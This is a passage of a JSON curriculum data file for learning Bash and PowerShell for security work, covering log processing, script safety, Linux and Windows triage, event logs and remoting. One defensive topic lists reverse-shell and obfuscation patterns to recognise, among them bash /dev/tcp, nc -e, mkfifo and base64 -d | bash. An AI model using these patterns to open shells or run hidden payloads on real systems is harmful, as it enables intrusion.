     [
      "Techniques",
      "top-N pattern `... | sort | uniq -c | sort -rn | head`; extract a field with awk; histogram by hour; count failed logins per IP; join two files by a key; parse JSON with jq"
     ]
    ],
    "dep": "Done when: given an SSH auth log you can produce the top 10 source IPs of failed logins, failures per hour, and the usernames targeted, each in a single pipeline.",
    "r": "GNU Coreutils manual",
    "u": "https://www.gnu.org/software/coreutils/manual/",
    "more": [
     {
      "l": "GNU grep manual",
      "u": "https://www.gnu.org/software/grep/manual/"
     },
     {
      "l": "GNU awk user's guide",
      "u": "https://www.gnu.org/software/gawk/manual/"
     },
     {
      "l": "GNU sed manual",
      "u": "https://www.gnu.org/software/sed/manual/"
     },
     {
      "l": "jq manual",
      "u": "https://jqlang.github.io/jq/manual/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 4: Data Wrangling (sed, awk, regular expressions, sort, uniq, jq)"
     }
    ]
   },
   {
    "t": "Variables, arrays and control flow",
    "sub": "C · Scripts and robustness",
    "d": 2,
    "why": "Scripts are the glue, and mistakes here cause skipped files or injection.",
    "learn": [
     [
      "Syntax",
      "name=value (no spaces); readonly; declare -a, -A, -i, -r; local; indexed arrays (arr=(a b c), ${arr[@]}, ${#arr[@]}, arr+=(x), ${!arr[@]}); associative arrays (declare -A m, m[key]=v); if, elif, else; [[ ]] vs [ ] vs test; file tests (-f, -d, -e, -r, -w, -x, -s) and string tests (-z, -n); numeric tests (-eq, -ne, -lt, -gt); =~; &&, ||, !; case and esac; for (list and C-style); while; until; break; continue; (( )); functions (name() { }, return, $1 to $9, $#, \"$@\", $*, shift, $0); { } and ( ) grouping"
     ],
     [
      "Techniques",
      "read a file line by line safely with `while IFS= read -r line; do ... done < file`; loop over files with `for f in ./*.log`; count with an associative array"
     ]
    ],
    "dep": "Done when: you can write a function that takes a file path, validates it, counts lines matching a pattern with an associative array, and returns an exit code.",
    "r": "Shell commands (Bash manual)",
    "u": "https://www.gnu.org/software/bash/manual/html_node/Shell-Commands.html",
    "more": [
     {
      "l": "BashGuide",
      "u": "https://mywiki.wooledge.org/BashGuide"
     },
     {
      "l": "Advanced Bash-Scripting Guide (PDF)",
      "u": "http://www.tldp.org/LDP/abs/abs-guide.pdf"
     }
    ],
    "video": [
     {
      "l": "Bash Scripting Tutorial for Beginners (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-bash-scripting-tutorial-for-beginners-161716",
      "n": "Variables, conditionals and loops"
     },
     {
      "l": "Bash Script with Practical Examples, full course (Amigoscode, YouTube)",
      "u": "https://classcentral.com/classroom/youtube-bash-script-with-practical-examples-full-course-92914",
      "n": "Worked examples"
     }
    ]
   },
   {
    "t": "Arguments, input and output",
    "sub": "C · Scripts and robustness",
    "d": 2,
    "why": "Tools that others can run in pipelines need clean interfaces.",
    "learn": [
     [
      "Commands",
      "getopts (optstring, OPTARG, OPTIND); read (-r, -p, -s, -t, -a); printf; mktemp (-d); basename; dirname; realpath; date (-u +%FT%TZ, -d @epoch); tput"
     ],
     [
      "Syntax",
      "$0, $#, $@, shift, [ -t 0 ] to detect a terminal, usage functions, here-documents for help text"
     ],
     [
      "Techniques",
      "parse -h, -f and -o options; accept a file or stdin; write logs to stderr and results to stdout; print machine-readable lines"
     ]
    ],
    "dep": "Done when: your script accepts -f FILE, -n COUNT and -h, reads stdin when no file is given, and prints a usage message on bad input.",
    "r": "Bourne shell builtins (getopts)",
    "u": "https://www.gnu.org/software/bash/manual/html_node/Bourne-Shell-Builtins.html",
    "more": [
     {
      "l": "BashFAQ",
      "u": "https://mywiki.wooledge.org/BashFAQ"
     },
     {
      "l": "Greg's Wiki: BashGuide",
      "u": "https://mywiki.wooledge.org/BashGuide"
     }
    ],
    "video": [
     {
      "l": "Bash Scripting Tutorial for Beginners (freeCodeCamp, YouTube)",
      "u": "https://classcentral.com/classroom/freecodecamp-bash-scripting-tutorial-for-beginners-161716",
      "n": "15 parts: introduction, basic commands, first script, variables and more"
     },
     {
      "l": "Bash Script with Practical Examples, full course (Amigoscode, YouTube)",
      "u": "https://classcentral.com/classroom/youtube-bash-script-with-practical-examples-full-course-92914",
      "n": "Scripts that take arguments"
     }
    ]
   },
   {
    "t": "Error handling, safety and debugging",
    "sub": "C · Scripts and robustness",
    "d": 2,
    "why": "Unsafe scripts delete data or hide failures during an incident.",
    "learn": [
     [
      "Syntax",
      "set -e, set -u, set -o pipefail, set -x, bash -n, bash -x; trap (EXIT, ERR, INT, TERM); $?; ||, &&; exit-code conventions (0, 1, 2, 126, 127, 128+n); command -v checks; readonly; IFS=$'\\n\\t'; ${var:?message} to refuse empty values; flock for lock files"
     ],
     [
      "Tools",
      "shellcheck, shfmt"
     ],
     [
      "Concepts",
      "set -e has caveats (conditions, subshells, pipelines); idempotent scripts; never run rm -rf on an unvalidated variable"
     ],
     [
      "Techniques",
      "a strict-mode header; a cleanup trap; a log function with UTC timestamps; ShellCheck-clean scripts"
     ]
    ],
    "dep": "Done when: ShellCheck reports no warnings, your script removes its temp files on Ctrl-C, and it refuses to run rm with an empty variable.",
    "r": "ShellCheck",
    "u": "https://www.shellcheck.net/",
    "more": [
     {
      "l": "ShellCheck (GitHub)",
      "u": "https://github.com/koalaman/shellcheck"
     },
     {
      "l": "BashPitfalls",
      "u": "https://mywiki.wooledge.org/BashPitfalls"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 2 introduces ShellCheck, and the Debugging lecture covers debugging"
     }
    ]
   },
   {
    "t": "Processes, jobs and /proc",
    "sub": "D · System, network and triage",
    "d": 2,
    "why": "Live response on Linux is mostly processes, sockets and /proc.",
    "learn": [
     [
      "Commands",
      "ps (aux, -ef, -eo pid,ppid,user,etime,cmd, --forest), top, htop, pgrep, pkill, kill (-TERM, -KILL, -HUP, -STOP, -CONT), jobs, bg, fg, disown, nohup, wait, timeout, nice, renice, lsof (-i, -p, -u), fuser, pstree, strace (-p, -f, -e trace=network,file, -o), systemctl (status, list-units, list-timers, is-enabled, cat), journalctl (-u, -b, --since, -p, -f), crontab -l -u"
     ],
     [
      "Concepts",
      "process tree and parent/child; PID and PPID; zombies and orphans; signals; daemons; /proc/PID/{cmdline, exe, cwd, environ, fd, maps, status}; a running binary whose file was deleted"
     ],
     [
      "Techniques",
      "find processes with odd parents or running from /tmp; list a process's open files and sockets; recover a deleted running binary through /proc/PID/exe; list cron and systemd timers"
     ]
    ],
    "dep": "Done when: you can list processes with their parents and start times, find what a PID has open (files and sockets), and name three signs of a suspicious process.",
    "r": "proc(5) man page",
    "u": "https://man7.org/linux/man-pages/man5/proc.5.html",
    "more": [
     {
      "l": "signal(7) man page",
      "u": "https://man7.org/linux/man-pages/man7/signal.7.html"
     },
     {
      "l": "Arch Wiki: systemd",
      "u": "https://wiki.archlinux.org/title/Systemd"
     },
     {
      "l": "Linux Journey",
      "u": "https://linuxjourney.com/"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 5: Command-line Environment (job control and signals)"
     }
    ]
   },
   {
    "t": "Networking from the shell",
    "sub": "D · System, network and triage",
    "d": 2,
    "why": "Recon, triage and spotting tunnels and beacons all use these tools.",
    "learn": [
     [
      "Commands",
      "ip (addr, route, link, neigh); ss (-tulpn, -s); ping; traceroute; mtr; dig (+short, +trace, record types); nslookup; host; curl (-sS, -I, -L, -o, -H, -d, --data-binary, -k, -x, --resolve, --max-time, -w); wget; nc or ncat (-l, -v, -z, -u, -w); ssh (-i, -p, -L, -R, -D, -J; ssh-keygen; ~/.ssh/config; known_hosts; authorized_keys); scp; rsync (-avz, --dry-run); tcpdump (-i, -nn, -w, -r, filters host, port, net, tcp, udp, and, or, not, -A, -X); openssl (s_client -connect, x509 -text); nmap (-sn, -sS, -sT, -sV, -p, -p-, -oA, --open, -Pn, -T); iptables or nft (list rules; read)"
     ],
     [
      "Concepts",
      "listening vs established sockets; mapping ports to processes; DNS record types; TLS handshake and certificate chains; SSH port forwarding and tunnels; cleartext vs encrypted protocols; scan only what you own or are authorized to test"
     ],
     [
      "Techniques",
      "list every listening socket with its process; capture 100 DNS packets to a pcap and read it back; test a certificate chain; recognize SSH tunnels (-L, -R, -D) as lateral-movement and exfiltration patterns"
     ]
    ],
    "dep": "Done when: you can list every listening socket with its process, capture DNS traffic to a pcap, and explain what `ssh -R 8080:localhost:22 host` exposes.",
    "r": "OpenSSH manual pages",
    "u": "https://www.openssh.com/manual.html",
    "more": [
     {
      "l": "curl documentation",
      "u": "https://curl.se/docs/"
     },
     {
      "l": "tcpdump man page",
      "u": "https://www.tcpdump.org/manpages/tcpdump.1.html"
     },
     {
      "l": "Nmap reference guide",
      "u": "https://nmap.org/book/man.html"
     }
    ],
    "video": [
     {
      "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
      "u": "https://missing.csail.mit.edu/2020",
      "n": "Lecture 5 covers remote machines and SSH"
     }
    ]
   },
   {
    "t": "Linux triage — users, logs, persistence and integrity",
    "sub": "D · System, network and triage",
    "d": 3,
    "why": "This is your first fifteen minutes on a suspect Linux host.",
    "learn": [
     [
      "Commands",
      "id, whoami, who, w, last, lastb, lastlog, sudo -l, journalctl, dmesg, crontab, systemctl list-unit-files, find -mtime, dpkg -V, rpm -V, sha256sum -c, lsmod, modinfo, mount, df"
     ],
     [
      "Concepts",
      "files — /etc/passwd, /etc/shadow (permissions), /etc/group, /etc/sudoers and sudoers.d, ~/.ssh/authorized_keys, /etc/ssh/sshd_config, /var/log/auth.log or /var/log/secure, syslog, wtmp, btmp, audit/audit.log; persistence — cron, systemd units and timers, rc.local, profile.d, shell startup files, LD_PRELOAD and ld.so.preload, SUID backdoors, kernel modules, new SSH keys; order of volatility (memory, network, processes, disk); log tampering; chain of custody"
     ],
     [
      "Techniques",
      "collect volatile data first; hash everything you collect; write to external media; record every command you run; know what a bad result looks like for each check"
     ]
    ],
    "dep": "Done when: your checklist covers users, logins, processes, sockets, persistence locations, recent changes and logs, and each step names the command and what a bad result looks like.",
    "r": "NIST SP 800-86: forensics in incident response",
    "u": "https://www.nist.gov/publications/guide-integrating-forensic-techniques-incident-response",
    "more": [
     {
      "l": "MITRE ATT&CK for Linux",
      "u": "https://attack.mitre.org/matrices/enterprise/linux/"
     },
     {
      "l": "man7.org Linux man pages",
      "u": "https://man7.org/linux/man-pages/"
     }
    ],
    "video": []
   },
   {
    "t": "Safe and unsafe shell — injection, pitfalls and malicious one-liners",
    "sub": "E · Safe and unsafe shell",
    "d": 3,
    "why": "You must both avoid these mistakes in your scripts and spot them in malware and vulnerable scripts.",
    "learn": [
     [
      "Concepts",
      "unquoted variables; word splitting and globbing; eval; command injection through filenames (spaces, newlines, a leading dash); curl | bash; predictable /tmp names and race conditions; PATH and LD_PRELOAD hijack; Shellshock (CVE-2014-6271) as history; argument injection (for example tar and find options); rm -rf with an empty variable; backticks; IFS abuse; read without -r"
     ],
     [
      "Techniques",
      "de-obfuscate by replacing the executor (| bash) with | cat; use `--` to end options; use find -print0 with xargs -0; use mktemp; ShellCheck review; spot obfuscation (base64 -d | bash, ${IFS}, hex and octal escapes, $'\\x41'); spot reverse-shell patterns (bash /dev/tcp, nc -e, mkfifo, python -c, perl -e)"
     ]
    ],
    "dep": "Done when: you can explain five injection pitfalls with a safe fix for each, and de-obfuscate a base64-encoded bash one-liner without executing it.",
    "r": "BashPitfalls",
    "u": "https://mywiki.wooledge.org/BashPitfalls",
    "more": [
     {
      "l": "OWASP: Command Injection",
      "u": "https://owasp.org/www-community/attacks/Command_Injection"
     },
     {
      "l": "GTFOBins",
      "u": "https://gtfobins.github.io/"
     }
    ],
    "video": [
     {
      "l": "Malware Analysis (Reversing Hub, YouTube, 8 parts)",
      "u": "https://classcentral.com/course/youtube-malware-analysis-63975",
      "n": "Part 4 shows crontab persistence tricks attackers use"
     }
    ]
   },
   {
    "t": "Project: ten log one-liners",
    "sub": "F · Proof projects",
    "d": 2,
    "why": "It proves you can answer log questions fast on any Linux box.",
    "learn": [
     [
      "Techniques",
      "ten pipelines saved with explanations (top IPs, failures per hour, usernames targeted, 404 scanners, user agents, status-code histogram, busiest minute, new accounts, sudo use, large downloads); sample logs; a README"
     ]
    ],
    "dep": "Done when: your repository has the ten pipelines, the sample log they run on, and the expected output of each.",
    "r": "GNU Coreutils manual",
    "u": "https://www.gnu.org/software/coreutils/manual/",
    "more": [
     {
      "l": "Loghub (public log datasets)",
      "u": "https://github.com/logpai/loghub"
     }
    ],
    "video": []
   },
   {
    "t": "Project: Linux triage collector script",
    "sub": "F · Proof projects",
    "d": 3,
    "why": "It proves safe scripting, evidence handling and the triage checklist in one tool.",
    "learn": [
     [
      "Techniques",
      "collect volatile data in order; hash every output; UTC timestamps; getopts; strict mode and trap; no dependencies beyond coreutils; ShellCheck clean; output to a chosen directory; a README that explains what each artifact is"
     ]
    ],
    "dep": "Done when: your repository has the script, a sample run on a lab VM, and a ShellCheck-clean result.",
    "r": "NIST SP 800-86",
    "u": "https://www.nist.gov/publications/guide-integrating-forensic-techniques-incident-response",
    "more": [
     {
      "l": "ShellCheck",
      "u": "https://www.shellcheck.net/"
     }
    ],
    "video": []
   },
   {
    "t": "Project: file-integrity monitor",
    "sub": "F · Proof projects",
    "d": 2,
    "why": "It proves hashing, find, diffing and scheduling, and it is a real defensive control.",
    "learn": [
     [
      "Techniques",
      "baseline with find and sha256sum; compare later runs; report new, changed and removed files; run from cron or a systemd timer; ignore noisy paths; store the baseline safely"
     ]
    ],
    "dep": "Done when: your repository has the script, a timer or cron entry, and a demo showing it catch a changed file.",
    "r": "Arch Wiki: systemd timers",
    "u": "https://wiki.archlinux.org/title/Systemd/Timers",
    "more": [
     {
      "l": "GNU findutils manual",
      "u": "https://www.gnu.org/software/findutils/manual/html_mono/find.html"
     }
    ],
    "video": []
   }
  ],
  "guide": "Watch MIT's Missing Semester lectures 1, 2, 4 and 5 (the shell, shell tools and scripting, data wrangling, command-line environment). Use the freeCodeCamp and Amigoscode courses for syntax practice. The text-processing topic matters most: repeat the exercises until you can answer a log question without notes.",
  "courses": [
   {
    "l": "The Missing Semester of Your CS Education (MIT, free lecture videos on YouTube)",
    "u": "https://missing.csail.mit.edu/2020",
    "n": "2020 lectures: The Shell, Shell Tools and Scripting, Editors (Vim), Data Wrangling, Command-line Environment, Version Control (Git), Debugging and Profiling, Metaprogramming, Security and Cryptography"
   },
   {
    "l": "Bash Scripting Tutorial for Beginners (freeCodeCamp, YouTube)",
    "u": "https://classcentral.com/classroom/freecodecamp-bash-scripting-tutorial-for-beginners-161716",
    "n": "15 parts: introduction, basic commands, first script, variables and more"
   },
   {
    "l": "Bash Script with Practical Examples, full course (Amigoscode, YouTube)",
    "u": "https://classcentral.com/classroom/youtube-bash-script-with-practical-examples-full-course-92914",
    "n": "33 parts of practical scripting"
   }
  ]
 },
 {
  "id": 4,
  "code": "PS",
  "title": "PowerShell",
  "tagline": "The Windows admin tool and the attacker's favorite.",
  "level": "Level 2 · Write",
  "why": "Windows is the main enterprise target, and PowerShell is both the administrator's tool and the attacker's favorite living-off-the-land tool.",
  "canDo": "Write admin and incident-response scripts of up to a few hundred lines, query Windows logs and system state, and read and de-obfuscate attacker PowerShell without running it.",
  "stop": [
   "Desired State Configuration",
   "Writing C#-heavy modules or .NET user interfaces",
   "PowerShell classes and runspaces beyond reading",
   "Exchange and Azure administration modules",
   "Writing offensive frameworks"
  ],
  "gate": "your repository with the Windows triage collector, the event-log report and the encoded-command write-up.",
  "subs": [
   "A · The language",
   "B · Windows system and logs",
   "C · Files, data and the web",
   "D · Defense and attack recognition",
   "E · Proof projects"
  ],
  "topics": [
   {
    "t": "How PowerShell works — objects, the pipeline and discovery",
    "sub": "A · The language",
    "d": 1,
    "why": "Everything else rests on the object pipeline, and reading attacker PowerShell needs it too.",
    "learn": [
     [
      "Concepts",
      "cmdlets (Verb-Noun); objects, not text; the pipeline passes objects; properties and methods; providers and PSDrives (FileSystem, Registry as HKLM: and HKCU:, Env:, Cert:, Variable:); Windows PowerShell 5.1 vs PowerShell 7; profiles; aliases (%, ?, gci, ls)"
     ],
     [
      "Cmdlets",
      "Get-Command, Get-Help (-Examples, -Full, -Online), Update-Help, Get-Member, Select-Object (-Property, -First, -Last, -ExpandProperty, -Unique), Where-Object, ForEach-Object, Sort-Object, Group-Object, Measure-Object, Format-Table, Format-List, Out-String, Out-File, Tee-Object, Compare-Object, Get-Alias"
     ],
     [
      "Techniques",
      "find the cmdlet for any task with Get-Command -Noun; inspect any object with Get-Member; filter on properties; shape output"
     ]
    ],
    "dep": "Done when: you can find the cmdlet for any task with Get-Command and Get-Help, and pipe objects through Where-Object, Select-Object and Sort-Object to answer a question.",
    "r": "PowerShell scripting overview",
    "u": "https://learn.microsoft.com/en-us/powershell/scripting/overview",
    "more": [
     {
      "l": "PowerShell learning path",
      "u": "https://learn.microsoft.com/en-us/training/paths/powershell/"
     },
     {
      "l": "PowerShell documentation",
      "u": "https://learn.microsoft.com/en-us/powershell/"
     }
    ],
    "video": [
     {
      "l": "PowerShell for IT Professionals (free course, 20 to 30 minute videos, YouTube)",
      "u": "https://www.classcentral.com/course/youtube-powershell-for-it-professionals-116679",
      "n": "Beginner course for administrators"
     },
     {
      "l": "Best free PowerShell courses (Class Central guide: Microsoft Learn path, John Savill's Master Class, Kamil Pro, PowerShell Koans)",
      "u": "https://classcentral.com/report/?p=83735",
      "n": "More free courses to choose from"
     }
    ]
   },
   {
    "t": "The language — variables, types, operators and control flow",
    "sub": "A · The language",
    "d": 2,
    "why": "Many bugs here are type or comparison surprises, and obfuscated scripts abuse these features.",
    "learn": [
     [
      "Syntax",
      "$var; [type] casting; strings (single vs double quotes, here-strings @\" \"@, $() subexpressions, -f format); arrays @(); hashtables @{}; [PSCustomObject]@{}; ranges 1..10; if, elseif, else; switch (-Regex, -Wildcard); foreach, for, while, do; break, continue; splatting @params; $null; $_ and $PSItem; comments"
     ],
     [
      "Concepts",
      "operators (-eq, -ne, -gt, -lt, -like, -notlike, -match, -notmatch, -contains, -in, -replace, -split, -join, -and, -or, -not, -is); case-insensitive by default (-ceq for case-sensitive); implicit type coercion; automatic variables ($?, $LASTEXITCODE, $Error, $PSVersionTable, $env:)"
     ],
     [
      "Techniques",
      "build an array of custom objects for CSV output; loop over event records; build strings safely"
     ]
    ],
    "dep": "Done when: you can build an array of custom objects from log lines and export it to CSV, and predict the result of five tricky comparisons.",
    "r": "about_Comparison_Operators",
    "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_comparison_operators",
    "more": [
     {
      "l": "PowerShell scripting overview",
      "u": "https://learn.microsoft.com/en-us/powershell/scripting/overview"
     }
    ],
    "video": [
     {
      "l": "PowerShell for IT Professionals (free course, 20 to 30 minute videos, YouTube)",
      "u": "https://www.classcentral.com/course/youtube-powershell-for-it-professionals-116679",
      "n": "Beginner course for administrators: help system, objects, pipeline, scripting"
     }
    ]
   },
   {
    "t": "Functions, scripts, modules and error handling",
    "sub": "A · The language",
    "d": 2,
    "why": "Reusable, safe functions make IR scripts trustworthy, and error handling avoids silent gaps in evidence.",
    "learn": [
     [
      "Syntax",
      "function name { param([Parameter(Mandatory)][string]$Path, [switch]$Force) }; [CmdletBinding()]; begin, process and end blocks; ValueFromPipeline; default values; validation attributes ([ValidateSet], [ValidateScript], [ValidateNotNullOrEmpty]); return and Write-Output; Write-Verbose, Write-Warning, Write-Error (avoid Write-Host); try, catch, finally; throw; dot-sourcing; Import-Module; Export-ModuleMember; #Requires; comment-based help"
     ],
     [
      "Concepts",
      "terminating vs non-terminating errors; $ErrorActionPreference and -ErrorAction (Stop, SilentlyContinue); $Error; Set-StrictMode -Version Latest"
     ],
     [
      "Techniques",
      "write a reusable function with validated parameters and pipeline input; report exactly what failed"
     ]
    ],
    "dep": "Done when: your function has validated parameters, pipeline input, verbose output and a try/catch that reports what failed.",
    "r": "about_Functions_Advanced",
    "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_functions_advanced",
    "more": [
     {
      "l": "about_Try_Catch_Finally",
      "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_try_catch_finally"
     }
    ],
    "video": [
     {
      "l": "PowerShell for IT Professionals (free course, 20 to 30 minute videos, YouTube)",
      "u": "https://www.classcentral.com/course/youtube-powershell-for-it-professionals-116679",
      "n": "Beginner course for administrators: help system, objects, pipeline, scripting"
     }
    ]
   },
   {
    "t": "Processes, services, tasks, users and the registry",
    "sub": "B · Windows system and logs",
    "d": 2,
    "why": "This is Windows live response and persistence hunting.",
    "learn": [
     [
      "Cmdlets",
      "Get-Process (-IncludeUserName, -Id), Get-CimInstance Win32_Process (ParentProcessId, CommandLine, ExecutablePath), Get-Service, Get-CimInstance Win32_Service (PathName, StartName, StartMode), Get-ScheduledTask, Get-ScheduledTaskInfo, Get-LocalUser, Get-LocalGroup, Get-LocalGroupMember, Get-ItemProperty and Get-ChildItem on the registry, Get-HotFix, Get-ComputerInfo, Get-NetTCPConnection (-State Listen, OwningProcess), Get-NetUDPEndpoint, Get-NetIPConfiguration, Get-DnsClientCache, Get-SmbShare, Get-SmbSession, Get-NetFirewallRule"
     ],
     [
      "Concepts",
      "parent and child processes; services vs scheduled tasks vs Run keys as persistence; CIM vs legacy WMI; the registry (HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run and RunOnce, the Services key, Image File Execution Options, AppInit_DLLs)"
     ],
     [
      "Techniques",
      "list processes with parent and command line; list autoruns; list local administrators; map listening ports to processes"
     ]
    ],
    "dep": "Done when: you can list processes with parent and command line, every Run-key entry, every non-Microsoft service, and every listening port with its owning process.",
    "r": "Get-CimInstance",
    "u": "https://learn.microsoft.com/en-us/powershell/module/cimcmdlets/get-ciminstance",
    "more": [
     {
      "l": "Sysinternals documentation",
      "u": "https://learn.microsoft.com/en-us/sysinternals/"
     },
     {
      "l": "MITRE ATT&CK: Persistence",
      "u": "https://attack.mitre.org/tactics/TA0003/"
     }
    ],
    "video": [
     {
      "l": "PowerShell for Incident Responders (BSides Cincinnati 2015, 19 parts)",
      "u": "https://classcentral.com/classroom/youtube-bsidescincy-2015-03-powershell-for-incident-responders-jesse-lands-258170",
      "n": "Live response with PowerShell"
     },
     {
      "l": "Old Dog, New Tricks: forensics with PowerShell (Jared Atkinson, 44CON, 39 minutes)",
      "u": "https://classcentral.com/course/youtube-old-dog-new-tricks-forensics-with-powershell-presented-by-jared-atkinson-164017",
      "n": "Forensics with PowerShell"
     }
    ]
   },
   {
    "t": "Windows event logs — Get-WinEvent and the IDs that matter",
    "sub": "B · Windows system and logs",
    "d": 3,
    "why": "Event logs are the main evidence on Windows, and PowerShell turns them into answers.",
    "learn": [
     [
      "Cmdlets",
      "Get-WinEvent (-LogName, -FilterHashtable with LogName, Id, StartTime, EndTime, ProviderName, Level; -FilterXPath, -MaxEvents, -ListLog, -Path for .evtx files), Get-EventLog (legacy; read), wevtutil (qe, epl, cl), [xml]$event.ToXml(), $event.Properties, Export-Csv"
     ],
     [
      "Concepts",
      "Security IDs — 4624 and 4625 (logon success and failure, with LogonType 2, 3, 5, 7, 10), 4634 and 4647 (logoff), 4648 (explicit credentials), 4672 (special privileges), 4688 (process creation with command line), 4697 and 7045 (service installed), 4698 and 4702 (scheduled task created or updated), 4720, 4722, 4724, 4728, 4732 (account and group changes), 4768, 4769, 4771 (Kerberos), 4776 (NTLM), 1102 and 104 (log cleared); 4104 and 4103 (PowerShell logging); Sysmon 1, 3, 7, 8, 10, 11, 13, 22 (read); log channels; event XML; retention and clearing"
     ],
     [
      "Techniques",
      "failed-logon counts by source IP and account; a process-creation timeline; service-install detection; log-clear detection"
     ]
    ],
    "dep": "Done when: you can list failed logons (4625) by source IP and logon type for the last day, find any 7045 service installs, and say what 1102 means.",
    "r": "Get-WinEvent",
    "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.diagnostics/get-winevent",
    "more": [
     {
      "l": "Windows Security Log Encyclopedia",
      "u": "https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/"
     },
     {
      "l": "Sysmon",
      "u": "https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon"
     }
    ],
    "video": [
     {
      "l": "Windows Event Logs: Zero to Hero (BSides Detroit 2017, 14 parts)",
      "u": "https://classcentral.com/classroom/youtube-windows-event-logs-zero-to-hero-nate-guagenti-adam-swan-138502",
      "n": "Which logs to collect and why"
     },
     {
      "l": "Parsing Event Logs for Free with PowerShell (PowerShell Summit 2023)",
      "u": "https://classcentral.com/course/youtube-powershell-summit-2023-parsing-event-logs-for-free-by-phil-bossman-335731",
      "n": "Parsing event logs with PowerShell"
     },
     {
      "l": "Introducing DeepBlueCLI: PowerShell for hunting through Windows event logs (Derbycon 2016, 49 minutes)",
      "u": "https://classcentral.com/course/youtube-211-introducing-deepbluecli-a-powershell-module-for-hunt-teaming-via-windows-event-logs-eric-conrad-257471",
      "n": "Hunting through event logs"
     }
    ]
   },
   {
    "t": "Files, hashing, text and data formats",
    "sub": "C · Files, data and the web",
    "d": 2,
    "why": "Triage and hunting on Windows hosts are file and text operations.",
    "learn": [
     [
      "Cmdlets",
      "Get-ChildItem (-Recurse, -Force, -File, -Hidden, -Filter, -Include), Get-Item, Get-Content (-Tail, -Wait, -Raw, -Encoding), Set-Content, Add-Content, Out-File, Select-String (-Pattern, -SimpleMatch, -Context, -CaseSensitive, -AllMatches), Get-FileHash (-Algorithm SHA256), Get-Acl, Get-AuthenticodeSignature, Copy-Item, Move-Item, Remove-Item, Compress-Archive, Expand-Archive, Import-Csv, Export-Csv, ConvertTo-Json, ConvertFrom-Json (-Depth), Select-Xml, Compare-Object, Test-Path, Resolve-Path"
     ],
     [
      "Classes and types",
      "[System.IO.File]::ReadAllBytes, [Convert]::ToBase64String and FromBase64String, [System.Text.Encoding]::UTF8, Unicode and ASCII (GetString, GetBytes)"
     ],
     [
      "Concepts",
      "encodings (UTF-16LE is the default for files in Windows PowerShell 5.1); Alternate Data Streams (Get-Item -Stream *); file timestamps (CreationTime, LastWriteTime, LastAccessTime); Authenticode signatures"
     ],
     [
      "Techniques",
      "hash a folder recursively; find unsigned executables in Program Files; search logs with Select-String; export results to JSON or CSV"
     ]
    ],
    "dep": "Done when: you can hash every .exe and .dll under a folder, flag files with no valid signature, and export the result to CSV.",
    "r": "Get-FileHash",
    "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/get-filehash",
    "more": [
     {
      "l": "Select-String",
      "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/select-string"
     },
     {
      "l": "about_Regular_Expressions",
      "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_regular_expressions"
     }
    ],
    "video": [
     {
      "l": "PowerShell for IT Professionals (free course, 20 to 30 minute videos, YouTube)",
      "u": "https://www.classcentral.com/course/youtube-powershell-for-it-professionals-116679",
      "n": "Beginner course for administrators: help system, objects, pipeline, scripting"
     },
     {
      "l": "Old Dog, New Tricks: forensics with PowerShell (Jared Atkinson, 44CON, 39 minutes)",
      "u": "https://classcentral.com/course/youtube-old-dog-new-tricks-forensics-with-powershell-presented-by-jared-atkinson-164017",
      "n": "File and artifact forensics"
     }
    ]
   },
   {
    "t": "Web, network and remoting",
    "sub": "C · Files, data and the web",
    "d": 2,
    "why": "Remoting is how admins and attackers move, and web cmdlets are how payloads are fetched.",
    "learn": [
     [
      "Cmdlets",
      "Invoke-WebRequest (-Uri, -Method, -Headers, -Body, -OutFile, -UseBasicParsing, -SessionVariable), Invoke-RestMethod, Test-NetConnection (-ComputerName, -Port, -TraceRoute), Resolve-DnsName, Get-NetAdapter, Invoke-Command (-ComputerName, -ScriptBlock, -Credential, -Session), New-PSSession, Enter-PSSession, Remove-PSSession, Enable-PSRemoting, Start-Job, Receive-Job, Start-Process, Start-Sleep"
     ],
     [
      "Classes and types",
      "System.Net.Sockets.TcpClient; System.Net.WebClient (read, for recognition: DownloadString, DownloadFile)"
     ],
     [
      "Concepts",
      "WinRM ports 5985 and 5986; Kerberos vs NTLM authentication; the double-hop problem; execution policy is a guard rail, not a security boundary; -File vs -Command; -NoProfile; -NonInteractive; the call operator &; SSH remoting in PowerShell 7"
     ],
     [
      "Techniques",
      "call a REST API with a token; test ports; run a read-only script block on a lab machine; know how remote execution appears in logs"
     ]
    ],
    "dep": "Done when: you can call a REST API with a token, test a port, and run a read-only script block on a lab machine over remoting.",
    "r": "Invoke-RestMethod",
    "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-restmethod",
    "more": [
     {
      "l": "Running remote commands",
      "u": "https://learn.microsoft.com/en-us/powershell/scripting/learn/remoting/running-remote-commands"
     },
     {
      "l": "Test-NetConnection",
      "u": "https://learn.microsoft.com/en-us/powershell/module/nettcpip/test-netconnection"
     }
    ],
    "video": [
     {
      "l": "PowerShell for Incident Responders (BSides Cincinnati 2015, 19 parts)",
      "u": "https://classcentral.com/classroom/youtube-bsidescincy-2015-03-powershell-for-incident-responders-jesse-lands-258170",
      "n": "Remote live response"
     },
     {
      "l": "PowerShell for IT Professionals (free course, 20 to 30 minute videos, YouTube)",
      "u": "https://www.classcentral.com/course/youtube-powershell-for-it-professionals-116679",
      "n": "Beginner course for administrators: help system, objects, pipeline, scripting"
     }
    ]
   },
   {
    "t": "Defensive PowerShell — logging, AMSI, language modes and JEA",
    "sub": "D · Defense and attack recognition",
